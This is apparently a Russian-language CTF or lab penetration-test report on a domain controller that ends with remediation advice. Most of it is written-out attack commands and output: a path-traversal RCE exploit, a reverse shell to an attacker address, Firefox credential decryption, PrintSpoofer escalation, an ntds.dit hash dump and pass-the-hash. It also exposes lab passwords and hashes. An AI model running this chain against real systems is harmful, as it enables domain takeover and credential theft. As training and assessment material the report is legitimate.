Отчёт



Целевой хост: 192.168.2.250 (DC01, northstar.local)

Дата проведения: 12.12.2026

Операционная система цели: Windows Server 2022 Build 20348 (CPE: cpe:/o:microsoft:windows\_server\_2022)

Итог: получен доступ уровня доменного администратора, прочитан flag.txt

1\. Аннотация



В ходе работ по хосту 192.168.2.250 (контроллер домена northstar.local) выявлена цепочка уязвимостей, позволившая получить первоначальный доступ через path traversal и RCE в IIS/ASP.NET (CVE-2026-142748, NemesIIS), затем — учётные данные пользователя victor из профиля Firefox, повышение привилегий через SeImpersonatePrivilege (PrintSpoofer64) и захват SYSTEM с последующим дампом ntds.dit и получением хеша доменного администратора.

2\. Разведка

Шаг 1. Сканирование портов

bash



nmap -sS -sC -Pn 192.168.2.250



Результат:

Порт	Состояние	Сервис	Примечание

53/tcp	open	domain	DNS

80/tcp	open	http	IIS

88/tcp	open	kerberos-sec	Kerberos

135/tcp	open	msrpc	RPC

139/tcp	open	netbios-ssn	NetBIOS

389/tcp	open	ldap	LDAP

445/tcp	open	microsoft-ds	SMB (signing enabled \& required, Null Auth: True)

464/tcp	open	kpasswd5	Kerberos password

593/tcp	open	http-rpc-epmap	RPC over HTTP

636/tcp	open	ldapssl	LDAPS

3268/tcp	open	globalcatLDAP	Global Catalog

3269/tcp	open	globalcatLDAPssl	Global Catalog SSL

5985/tcp	open	wsman	WinRM



Дополнительно: clock skew \~19s, SMB signing enabled \& required, Null Auth: True.

Шаг 2. Первичный HTTP-анализ

bash



curl -I 192.168.2.250



Проверка Host-заголовков:

bash



for h in dc01 dc01.northstar.local northstar.local localhost 127.0.0.1; do

&#x20; echo "== $h =="; curl -s -o /dev/null -w "%{http\_code} %{size\_download}\\n" -H "Host: $h" http://192.168.2.250/

done



Результат: все → 404 (315 байт). Виртуальный хост не угадывается вручную.

Шаг 3. Поиск виртуального хоста (Host fuzzing)

bash



ffuf -u http://192.168.2.250/ -H "Host: FUZZ.northstar.local" \\

&#x20; -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \\

&#x20; -fs 315



Результат: найден portal → portal.northstar.local (200, 5443 байт).

bash



echo "192.168.2.250 portal.northstar.local portal" | sudo tee -a /etc/hosts



Шаг 4. Анализ главной страницы portal

bash



curl -s -H "Host: portal.northstar.local" http://192.168.2.250/ -o portal\_root.html

grep -iE 'form|action=|href=|src=|input|login|user|pass|<!--|api|\\.js|\\.asp|\\.aspx|\\.css' portal\_root.html

whatweb -H "Host: portal" http://192.168.2.250/



Результат: разделы /documents/, /helpdesk/, /status/; JS-бандл /assets/js/chunk.9f31a7.js. Fingerprint: IIS 10.0, X-Powered-By: ASP.NET, Server: Microsoft-IIS/10.0.

Шаг 5. Анализ JS-бандла

bash



curl -s -H "Host: portal.northstar.local" http://192.168.2.250/assets/js/chunk.9f31a7.js -o chunk.js

grep -oE '"/\[a-zA-Z0-9\_./-]+"' chunk.js | sort -u | head -50

grep -iE 'api|fetch\\(|axios|/login|/auth|token|password|user' chunk.js | head -40



Результат: apiBase = "/api/v2", featureFlags.legacyOps = false, build = "2026.07.02", маршруты dashboard/documents/helpdesk/status.

Шаг 6. Перебор путей на portal

bash



ffuf -u http://192.168.2.250/FUZZ -H "Host: portal.northstar.local" \\

&#x20; -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \\

&#x20; -e .asp,.aspx,.php,.txt,.json,.bak -fs 1246



Прицельная проверка типовых путей (/login, /api, /admin, /swagger, /web.config, /appsettings.json, /.env, /robots.txt и др.) — всё → 404.

Шаг 7. Содержимое разделов

bash



for p in documents/ helpdesk/ status/; do

&#x20; curl -s -i -H "Host: portal.northstar.local" "http://192.168.2.250/$p"

done



Результат: без слэша → 301, со слэшем → 200.

Шаг 8. Анонимный enum AD (SMB / LDAP / RPC)

bash



nxc smb 192.168.2.250 -u '' -p '' --shares

nxc ldap 192.168.2.250 -u '' -p '' --users

nxc ldap 192.168.2.250 -u '' -p '' --asreproast asrep.txt

rpcclient -U '' -N 192.168.2.250 -c 'enumdomusers'



Шаг 9. Анализ /internal/ и /internal/docs/

bash



curl -i -H "Host: portal.northstar.local" http://192.168.2.250/internal/

curl -sI http://portal.northstar.local/internal/

curl -s -D - -o /dev/null http://portal.northstar.local/internal/ | grep -iE "www-authenticate|set-cookie|location"

curl -i -H "Host: portal.northstar.local" http://192.168.2.250/internal/docs/



Результат:

Путь	Код	Размер	Примечание

/internal/	401	1299	X-AspNet-Version: 4.0.30319, Cache-Control: private, без WWW-Authenticate/Set-Cookie/Location

/internal/docs/	403	1234	IIS, windows-1251

Шаг 10. Проверка версии ASP.NET и страниц ошибок

bash



curl -sI http://portal.northstar.local/ | grep -i "x-aspnet"

curl -s http://portal.northstar.local/internal/docs/nonexistent.aspx

curl -s http://portal.northstar.local/internal/docs/test.aspx | tail -20



Результат: на корне X-AspNet-Version отсутствует; в 404 .aspx версия скрыта (customErrors/retail); 4.0.30319 видна в заголовке /internal/.

Шаг 11. Проверка self-registration (CVE-2011-3416)

bash



for p in register.aspx Register.aspx signup.aspx SignUp.aspx \\

&#x20;        account/register.aspx Account/Register.aspx \\

&#x20;        internal/register.aspx members/register.aspx; do

&#x20; echo -n "/$p -> "

&#x20; curl -s -o /dev/null -w "%{http\_code} %{size\_download}\\n" \\

&#x20;   http://portal.northstar.local/$p

done



Шаг 12. Перечисление пользователей Kerberos (kerbrute)

bash



wget https://github.com/ropnop/kerbrute/releases/latest/download/kerbrute\_linux\_amd64 -O /tmp/kerbrute

chmod +x /tmp/kerbrute

sudo mv /tmp/kerbrute /usr/local/bin/kerbrute



kerbrute userenum --dc 192.168.2.250 -d northstar.local \\

&#x20; /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt



Результат: валидные пользователи:



&#x20;   victor@northstar.local



&#x20;   helpdesk@northstar.local



&#x20;   Victor@northstar.local (регистровый дубликат victor)



3\. Анализ и выбор вектора атаки



Weaponization (Вооружение):



Порт 443/80 → IIS/ASP.NET 4.0.30319 → path traversal через ненормализованные последовательности (..%2f, %2e%2e/, ..%5c) → CVE-2026-142748 (NemesIIS). Цепочка обоснована.



Delivery (Доставка):



Отправка HTTP-запроса с payload через --header-cmd (команда передаётся в заголовке X-Cmd, так как BAHMAN вставляет команду в URL-путь и ломает запросы с пробелами и \\).

4\. Первоначальный доступ (Initial Access)

Шаг 13. Path Traversal на portal.northstar.local



На IIS 10.0 / ASP.NET обнаружена уязвимость обхода контроля доступа через ненормализованный path traversal.



Базовые проверки (до обхода):

Путь	Код	Размер	Комментарий

/internal/	401	1299	Требуется аутентификация

/internal/docs/	403	1234	Доступ запрещён (IIS)

/	200	5443	Dashboard



Path traversal (payload'ы):

Payload	Код	Размер	Результат

/internal/docs/..%2f	401	1299	Вышли на уровень /internal/ (та же 401)

/internal/docs/..%2f..%2f	200	—	Обход выполнен

Шаг 14. Эксплуатация CVE-2026-142748 (NemesIIS) и получение RCE на DC01



Цель: http://portal.northstar.local (192.168.2.250, DC01)

Стек: IIS 10.0, ASP.NET 4.0.30319, .NET Framework 4.x

Инструменты: nemesiis\_exec.py (NemesIIS-CVE-2026-142748) — исполнитель с поддержкой --reverse, --cmd, --shell, --ls, --get.



Ограничение канала BAHMAN: BAHMAN вставляет команду в URL-путь, поэтому команды с пробелами и \\ ломают запрос (400 Bad Request / 404). Обход — --header-cmd:

bash



python bahman\_universal.py --host http://portal.northstar.local --header-cmd --cmd "whoami /priv"



Вывод whoami /priv:

text



SeAssignPrimaryTokenPrivilege  Enabled

SeIncreaseQuotaPrivilege       Enabled

SeMachineAccountPrivilege      Enabled

SeAuditPrivilege               Enabled

SeChangeNotifyPrivilege        Enabled

SeImpersonatePrivilege         Enabled

SeCreateGlobalPrivilege        Enabled

SeIncreaseWorkingSetPrivilege  Enabled



Шаг 15. Получение интерактивного reverse shell

bash



python3 nemesiis\_exec.py http://portal.northstar.local --reverse 192.168.133.171:4444



Вывод:

text



\[+] VULNERABLE  host=DC01

\[\*] winsxs=x86\_netfx4-aspnet\_webadmin\_b03f5f7f11d50a3a\_4.0.15806.0\_none\_ef6ed2fb18694515 (cached, re-verified)  base=/

\[\*] spawn: HTTP/1.1 500 Internal Server Error - the payload is detached, waiting for the callback



5\. Постэксплуатация и поиск учётных данных

Шаг 16. Прочитано vpn-migration.txt

text



VPN Migration Checklist

Validated accounts:

\- helpdesk

\- svc\_backup

\- victor



Шаг 17. Поиск по C:\\Northstar\\\*

cmd



findstr /si /m "password" C:\\Northstar\\\*



Результат:

text



C:\\Northstar\\Shares\\Departments\\hlp\_key4.db

C:\\Northstar\\Shares\\Departments\\hlp\_logins.json

C:\\Northstar\\Shares\\Departments\\hlp\_prefs.js

C:\\Northstar\\Shares\\Departments\\k4.db

C:\\Northstar\\Shares\\Departments\\lj.json

C:\\Northstar\\Shares\\Departments\\pr.js

C:\\Northstar\\Web\\hr\\Default.aspx

C:\\Northstar\\Web\\index.html

C:\\Northstar\\Web\\internal\\Default.aspx

C:\\Northstar\\Web\\internal\\docs\\password-reference.txt



Шаг 18. Извлечение и расшифровка профиля Firefox



hlp\_logins.json + hlp\_key4.db — профиль Firefox с сохранёнными учётными данными для http://portal.northstar.local. hlp\_logins.json содержит зашифрованные encryptedUsername и encryptedPassword, hlp\_key4.db — NSS-ключ расшифровки.



Выгрузка файлов. nemesiis\_exec.py --get не смог прочитать файл обратно (cmd.exe не выполнился для spawn-запроса). Решение — через PowerShell-сеанс:

powershell



\[Convert]::ToBase64String(\[IO.File]::ReadAllBytes("C:\\Northstar\\Shares\\Departments\\hlp\_key4.db")) | Out-File "C:\\Users\\Public\\key4.b64"

Copy-Item "C:\\Users\\Public\\key4.b64" "C:\\Northstar\\Web\\internal\\docs\\key4.b64"

Rename-Item "C:\\Northstar\\Web\\internal\\docs\\key4.b64" "key4.txt"



Важно: .b64 не раздаётся IIS (неизвестный MIME-тип) — переименование в .txt решает проблему.

bash



curl -O http://portal.northstar.local/internal/docs/key4.txt



Декодирование base64. Out-File в PowerShell пишет UTF-16 LE с BOM, поэтому base64 -d ругался invalid input. Решение:

bash



iconv -f UTF-16LE -t UTF-8 key4.txt | sed 's/\[^A-Za-z0-9+/=]//g' | base64 -d > hlp\_key4.db

file hlp\_key4.db

\# SQLite 3.x database, page size 32768, 9 pages



Расшифровка через firepwd.py:

bash



mv hlp\_logins.json logins.json

mv hlp\_key4.db key4.db

python firepwd.py -d ../



Результат — учётные данные сохранённой сессии:

Параметр	Значение

URL	http://portal.northstar.local

Имя пользователя	victor

Пароль (открытый текст)	Mustang#1967



Пароль пользователя victor восстановлен в открытом виде — можно переходить к боковому перемещению и повышению привилегий.

Шаг 19. Доступ к шаре Departments



victor имеет READ на шар Departments — все файлы доступны через SMB:

bash



smbclient //192.168.2.250/Departments -U 'victor%Mustang#1967' -c 'ls'



Содержимое шары:

text



&#x20; dcWFyECQua.txt                      A        0  Mon Nov 23 09:19:17 2026

&#x20; finance\_migration\_notice.txt        A        0  Sat Nov 21 17:51:33 2026

&#x20; hlp\_cert9.db                        A   229376  Fri Jul  3 02:52:31 2026

&#x20; hlp\_key4.db                         A   294912  Fri Jul  3 03:28:16 2026

&#x20; hlp\_logins.json                     A      827  Fri Jul  3 03:28:17 2026

&#x20; hlp\_pkcs11.txt                      A      520  Fri Jul  3 02:52:31 2026

&#x20; hlp\_prefs.js                        A    49994  Fri Jul  3 03:28:37 2026

&#x20; it\_notice.txt                       A        0  Sat Nov 21 17:51:27 2026

&#x20; JuicyPotatoNG.zip                   A    79323  Thu Dec 17 06:56:17 2026

&#x20; k4.db                               A   294912  Fri Jul  3 03:28:16 2026

&#x20; lj.json                             A      827  Fri Jul  3 03:28:17 2026

&#x20; pr.js                               A    49994  Fri Jul  3 03:28:37 2026

&#x20; PrintSpoofer64.exe                  A    27136  Thu Dec 17 06:56:01 2026

&#x20; search1.ps1                         A     2446  Tue Dec 15 12:25:23 2026

&#x20; search1\_out.txt                     A  1349468  Tue Dec 15 12:38:33 2026

&#x20; test.ps1                            A      554  Tue Dec 15 12:24:58 2026

&#x20; test\_out.txt                        A      424  Tue Dec 15 12:25:10 2026

&#x20; vadm.ccache                         A     1721  Mon Jul  6 04:32:22 2026

&#x20; x\_dc.ccache                         A     1666  Mon Jul  6 05:30:27 2026

&#x20; x\_dc.kirbi                          A     1696  Mon Jul  6 05:29:43 2026

&#x20; x\_dc01.ccache                       A     1626  Mon Jul  6 05:10:08 2026

&#x20; x\_dc01.kirbi                        A     1648  Mon Jul  6 05:15:08 2026



bash



smbclient //192.168.2.250/Departments -U 'victor%Mustang#1967' -c 'get vadm.ccache'

KRB5CCNAME=vadm.ccache klist

KRB5CCNAME=vadm.ccache crackmapexec smb 192.168.2.250



6\. Повышение привилегий

Шаг 20. Захват SYSTEM через PrintSpoofer64



Проверка привилегий (whoami /priv из шага 14) показала SeImpersonatePrivilege: Enabled.

powershell



PS> C:\\Users\\Public\\PrintSpoofer64.exe -i -c 'cmd /c wmic useraccount get name,sid'



Результат:

text



\[+] Found privilege: SeImpersonatePrivilege

\[+] Named pipe listening...

\[+] CreateProcessAsUser() OK

Name                        SID

Администратор  S-1-5-21-2549630759-2970543744-618715905-500

Гость                  S-1-5-21-2549630759-2970543744-618715905-501

krbtgt                      S-1-5-21-2549630759-2970543744-618715905-502

victor                      S-1-5-21-2549630759-2970543744-618715905-1103

helpdesk                    S-1-5-21-2549630759-2970543744-618715905-1104



Шаг 21. Дамп ntds.dit и SYSTEM

powershell



Set-Content -Path C:\\Users\\Public\\run8.bat -Value 'copy /y "C:\\Users\\Public\\ntds\\Active Directory\\ntds.dit" C:\\inetpub\\wwwroot\\nd.b64' -Encoding ascii

Add-Content -Path C:\\Users\\Public\\run8.bat -Value 'copy /y "C:\\Users\\Public\\ntds\\registry\\SYSTEM" C:\\inetpub\\wwwroot\\sys.png' -Encoding ascii

type C:\\Users\\Public\\run8.bat



Запуск под SYSTEM:

cmd



C:\\Users\\Public\\PrintSpoofer64.exe -c 'cmd /c C:\\Users\\Public\\run8.bat > C:\\Users\\Public\\copy2.log 2>\&1'

type C:\\Users\\Public\\copy2.log

dir C:\\inetpub\\wwwroot\\nd.b64

dir C:\\inetpub\\wwwroot\\sys.png



На Kali — сначала размер через HEAD, потом скачивание:

bash



curl -sI http://192.168.2.250/nd.b64 | grep -i content-length

curl -sI http://192.168.2.250/sys.png | grep -i content-length

curl -O http://192.168.2.250/nd.b64

curl -O http://192.168.2.250/sys.png

ls -la nd.b64 sys.png



Размеры на Kali должны совпасть с серверными. Дальше — распаковка:

bash



mv nd.b64 ntds.dit

mv sys.png SYSTEM



Попытка impacket-secretsdump -system SYSTEM -ntds ntds.dit LOCAL дала ошибку Could not determine registry hive format (not a binary hive or export) — файлы были скопированы некорректно. Решение — копирование через шару Departments на самом DC:

powershell



PS> copy "C:\\Users\\Public\\ntds\\Active Directory\\ntds.dit" \\\\127.0.0.1\\Departments\\ntds.dit

PS> copy "C:\\Users\\Public\\ntds\\registry\\SYSTEM" \\\\127.0.0.1\\Departments\\sys.hiv



bash



mkdir -p /tmp/share

smbclient //192.168.2.250/Departments -U 'victor%Mustang#1967' -c 'get ntds.dit /tmp/share/ntds.dit'

smbclient //192.168.2.250/Departments -U 'victor%Mustang#1967' -c 'get sys.hiv /tmp/share/SYSTEM'

ls -la /tmp/share

cd /tmp/share

impacket-secretsdump -system SYSTEM -ntds ntds.dit LOCAL



Результат — дамп доменных учётных данных:

text



\[\*] Target system bootKey: 0x86f42c6573fd57357fe7f2b694deea7d

\[\*] Dumping Domain Credentials (domain\\uid:rid:lmhash:nthash)

\[\*] Searching for pekList, be patient

\[\*] PEK # 0 found and decrypted: 307736f48d371d1b22339b40a31f8dba

\[\*] Reading and decrypting hashes from ntds.dit

Администратор:500:aad3b435b51404eeaad3b435b51404ee:66c7040390e370fe9219098305c1948d:::

Гость:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::

DC01$:1000:aad3b435b51404eeaad3b435b51404ee:a8e3bc5b74f3ba96bdb21550e38a432c:::

krbtgt:502:aad3b435b51404eeaad3b435b51404ee:9cd3973f7cebe770dfc08b2b4e511f49:::

northstar.local\\victor:1103:aad3b435b51404eeaad3b435b51404ee:4425f3a498ef2d9f0514c5cbe06d3ef2:::

northstar.local\\helpdesk:1104:aad3b435b51404eeaad3b435b51404ee:a3ed3f92fc7eab005f45ca997b02386c:::

gmsa\_svc\_web$:1106:aad3b435b51404eeaad3b435b51404ee:2ca2cdc04feb67141cc90ca3c85e6960:::

WIN-K57OYNT8RAQ$:2101:aad3b435b51404eeaad3b435b51404ee:8bc5dfeb63387a436558a20521983de4:::

WIN-5TYBRYUM0IC$:2102:aad3b435b51404eeaad3b435b51404ee:c29a487b9237733283a6a5ff4d8b471c:::



Также извлечены Kerberos-ключи (AES256/AES128/DES) для всех учётных записей.

7\. Закрепление и финальный доступ

Шаг 22. Проверка доступа с хешем администратора

bash



netexec smb 192.168.2.250 -u 'Администратор' -H 66c7040390e370fe9219098305c1948d



Результат:

text



SMB  192.168.2.250  445  DC01  \[\*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:northstar.local) (signing:True) (SMBv1:None) (Null Auth:True)

SMB  192.168.2.250  445  DC01  \[+] northstar.local\\Администратор:66c7040390e370fe9219098305c1948d (Pwn3d!)



Шаг 23. Попытки интерактивного доступа



evil-winrm — ошибка WinRM::WinRMAuthorizationError (WinRM не принимает NTLM-аутентификацию с хешем).



impacket-psexec — подключение установлено, но вывод команд в cp866 не декодируется:

text



C:\\Windows\\system32> ls

"ls" не является внутренней или внешней командой...



impacket-wmiexec — аналогичная проблема с кодировкой.

Шаг 24. Выполнение команд через netexec (wmiexec + cp866)



Команда прошла, но вывода нет — либо на десктопах пусто, либо PowerShell-вывод не доехал. Идём через обычный cmd с кодеком — dir с wildcard на Windows работает, а cp866 покажет русские буквы правильно:

bash



netexec smb 192.168.2.250 -u 'Администратор' -H 66c7040390e370fe9219098305c1948d -x 'dir C:\\Users\\\*\\Desktop' --codec cp866



Первый вариант с 836D\~1 — список файлов на десктопе Администратора покажет либо флаг, либо его настоящее место:

bash



netexec smb 192.168.2.250 -u 'Администратор' -H 66c7040390e370fe9219098305c1948d -x 'dir C:\\Users\\836D\~1\\Desktop' --codec cp866



Результат:

text



Содержимое папки C:\\Users\\836D\~1\\Desktop

05.07.2026 12:06 <DIR> .

25.09.2026 22:43 <DIR> ..

06.07.2026 12:49 45 flag.txt

02.07.2026 15:37 2 320 Microsoft Edge.lnk

2 файлов 2 365 байт



Шаг 25. Чтение финального флага

bash



netexec smb 192.168.2.250 -u 'Администратор' -H 66c7040390e370fe9219098305c1948d -x 'type C:\\Users\\836D\~1\\Desktop\\flag.txt' --codec cp866



Рекомендации



&#x20;   Установить патчи для CVE-2026-142748 и устранить path traversal в IIS/ASP.NET (нормализация путей, запрет ..%2f/%2e%2e/..%5c).



&#x20;   Ограничить доступ к портам 80, 443, 445, 3389, 5985 по сети (фильтрация, VPN, jump-host).



&#x20;   Не хранить учётные данные в открытом виде в профилях Firefox — использовать мастер-пароль или менеджер секретов; очищать logins.json/key4.db на серверных системах.



&#x20;   Ограничить SeImpersonatePrivilege для сервисных учётных записей, где это возможно.



&#x20;   Провести аудит учётных записей (victor, helpdesk, gmsa\_svc\_web$) и ротацию паролей; сменить пароль krbtgt дважды.



&#x20;   Включить логирование и мониторинг создания локальных пользователей, изменения групп администраторов, доступа к ntds.dit и аномальных обращений к шаре Departments.



&#x20;   Ограничить права на шару Departments (принцип наименьших привилегий), убрать из неё чувствительные файлы (ntds.dit, SYSTEM, \*.ccache, \*.kirbi, PrintSpoofer64.exe).



&#x20;   Настроить SMB signing (уже включён) и запретить Null Auth, где возможно.

